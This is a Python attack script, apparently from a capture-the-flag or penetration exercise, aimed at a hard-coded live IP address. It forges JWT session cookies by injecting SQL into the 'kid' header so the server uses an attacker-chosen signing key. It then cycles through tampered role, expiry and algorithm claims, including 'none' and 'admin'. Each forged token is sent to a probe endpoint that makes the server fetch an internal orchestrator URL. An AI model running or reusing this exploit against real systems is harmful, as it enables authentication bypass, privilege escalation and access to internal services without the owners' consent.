import json,time,base64,hmac,hashlib,urllib.request,urllib.error
B="http://20.207.193.56:8796"
KEY=b"mykey42"
KID="' UNION SELECT 'mykey42' -- "
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def mk(header,payload,key=KEY):
    h=b64u(json.dumps(header,separators=(",",":")).encode())
    p=b64u(json.dumps(payload,separators=(",",":")).encode())
    sig=b64u(hmac.new(key,f"{h}.{p}".encode(),hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"
def call(tok, path="/api/probe", data=None, hdr=None):
    hd={"Cookie":"ct_session="+tok}
    if hdr: hd.update(hdr)
    if path=="/api/probe": data={"url":"http://orchestrator:9000/health"}
    req=urllib.request.Request(B+path, data=json.dumps(data).encode() if data is not None else None, headers={**hd,"Content-Type":"application/json"})
    try:
        with urllib.request.urlopen(req,timeout=15) as r: return r.status,r.read().decode(errors="replace")[:600]
    except urllib.error.HTTPError as e: return e.code,e.read().decode(errors="replace")[:600]
    except Exception as e: return -1,str(e)[:300]
base={"email":"agent72@example.com","role":"operator","exp":int(time.time())+3600}
tests=[]
for role in [["operator"],{"operator":1},None,1,True,"admin","Operator"," operator"]:
    p=dict(base); p["role"]=role; tests.append((f"role={role!r}",{"alg":"HS256","typ":"JWT","kid":KID},p))
for kid in [123,None,["a"],{"a":1},True,["' UNION SELECT 'mykey42' -- "]]:
    tests.append((f"kid={kid!r}",{"alg":"HS256","typ":"JWT","kid":kid},base))
for email in [{"a":1},["x"],None,123]:
    p=dict(base); p["email"]=email; tests.append((f"email={email!r}",{"alg":"HS256","typ":"JWT","kid":KID},p))
for exp in ["abc",None,{},[1],-1,1.5]:
    p=dict(base); p["exp"]=exp; tests.append((f"exp={exp!r}",{"alg":"HS256","typ":"JWT","kid":KID},p))
# weird alg header
for alg in ["none","HS512","RS256",None,123]:
    tests.append((f"alg={alg!r}",{"alg":alg,"typ":"JWT","kid":KID},base))
for name,h,p in tests:
    try: tok=mk(h,p)
    except Exception as e: print(name,"mkerr",e); continue
    st,b=call(tok)
    print(f"{name:30} -> {st} {b[:300]!r}")
    time.sleep(0.4)
